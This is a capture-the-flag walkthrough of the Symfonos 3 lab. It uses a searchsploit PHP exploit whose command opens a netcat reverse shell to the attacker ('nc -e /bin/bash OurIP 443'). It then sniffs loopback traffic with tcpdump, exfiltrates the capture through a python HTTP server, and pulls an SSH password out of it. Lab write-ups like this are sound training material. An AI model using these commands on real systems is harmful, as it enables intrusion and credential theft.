____________

- This exercise demonstrates how to execute **local passive sniffing** to capture critical authentication data and escalate privileges by intercepting internal **loopback traffic**.

     We will run the **CTF SYMFONOS 3** (Due to educational reasons we will solve this CTF since the exploit it-self, finding the vulnerability itself in something separate)

<img width="1186" height="256" alt="Captura de pantalla 2026-07-07 175657" src="https://github.com/user-attachments/assets/99e6f6b7-0c8f-4ecf-ba17-d25ff1bf590b" />

- Initially we get the necessary exploit by using the **searchsploit tool**

```
php 34766.php -u http://VictimIP/cgi-bin/underworld/ -c "nc -e /bin/bash OurIP 443"
```
     Exploit sintaxis

<img width="819" height="50" alt="Captura de pantalla 2026-07-07 181637" src="https://github.com/user-attachments/assets/21b1d283-bec5-4af6-b363-cce6300b97a1" />

- Exploit allow us to obtain a **low-privilege SHELL** that's why we need to execute **nc (netcat)** to obtain our SHELL in our **Attacker PC**  and of course the **TTY treatment**

<img width="499" height="246" alt="Captura de pantalla 2026-07-04 235054" src="https://github.com/user-attachments/assets/49149eda-2319-4e15-8b82-bad444ac9dcd" />

<img width="546" height="57" alt="Captura de pantalla 2026-07-04 235136" src="https://github.com/user-attachments/assets/af2dbba3-2a16-4e8a-8010-05305658ee6d" />
      We are logged in as **cerberus**
 
- At this point is important to understand how a **man in the middle attack** works and in general a **passive sniffing** is executed, as minimal aspect we need to locate a network, Specifically a **vulnerable network** that allows us to spy on it, Let's take a closer look at this:

Passive sniffing exists in vulnerable contexts where a hub is in use, which makes it much easier for hackers to monitor and capture network traffic without actively injecting any packets into the network. The absence of injected packets and traffic modifications makes this attack completely stealthy.

```
The primary danger of passive sniffing is its invisibility.
```

     A main factor that contributes to the danger of this execution is the fact that encryption is not used as it should be. A clear example of this is HTTP, where information is transmitted in cleartext instead of being encrypted like HTTPS via TLS/SSL.

- This **CTF** possess a background process (**lo loopback**) which is the key due to there is a **file with the critical information** which is being execute on it. For this reason we will make use of a tool to capture the background processes. 

     We can get that tool from the next repository
     [DominicBreuker/pspy: Monitor linux processes without root permissions](https://github.com/DominicBreuker/pspy)

```
wget https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64
```

- We need to install it in the **/tmp** directory

<img width="1912" height="385" alt="Captura de pantalla 2026-07-04 235248" src="https://github.com/user-attachments/assets/fea4dfc5-87a1-47df-bdf9-3ff6c5a25927" />

- Let's run it

<img width="1889" height="763" alt="Captura de pantalla 2026-07-04 235438" src="https://github.com/user-attachments/assets/1c95b6f0-c532-4ba4-84ca-af79c358e7c9" />

<img width="1038" height="81" alt="Captura de pantalla 2026-07-04 235624" src="https://github.com/user-attachments/assets/8a3de731-461a-45d0-8e24-52d6e2af01a1" />

- We have founded a file, which contains the critical information, as we see is runed in the **127.0.0.1** it's on the **loopback interface** that's why we nees to execute the **tcpdump** as below in order to write the traffic in a specific file

<img width="668" height="218" alt="Captura de pantalla 2026-07-05 000506" src="https://github.com/user-attachments/assets/44cf3e39-a585-410e-9bf8-02039cae32c3" />

- Once we waited a couple minutes to capture the traffic we canceled the process, and it's time to open a **HTTP Server** with ***python3 -m http.server 8000*** on the victim machine and use **wget http://VictimIP:8000/file.pcap** on the **Attacker machine** to download the traffic captured file.

     Now is the moment to use **Wireshark** to analyze the file

<img width="1881" height="593" alt="Captura de pantalla 2026-07-05 000723" src="https://github.com/user-attachments/assets/50552320-a433-4438-8a4e-b814ff6f8617" />

<img width="1424" height="115" alt="Captura de pantalla 2026-07-05 000849" src="https://github.com/user-attachments/assets/0b32d2b9-83ed-4537-b54c-61f8fc0d1a5f" />

- In the traffic captured we can see a password for the username **hades**, let's use it to connect in the protocol **ssh**

<img width="685" height="302" alt="Captura de pantalla 2026-07-05 143858" src="https://github.com/user-attachments/assets/b9ab2a7b-17bd-4785-9c3f-7b7218d21b17" />

- Credentials worked successfully to login
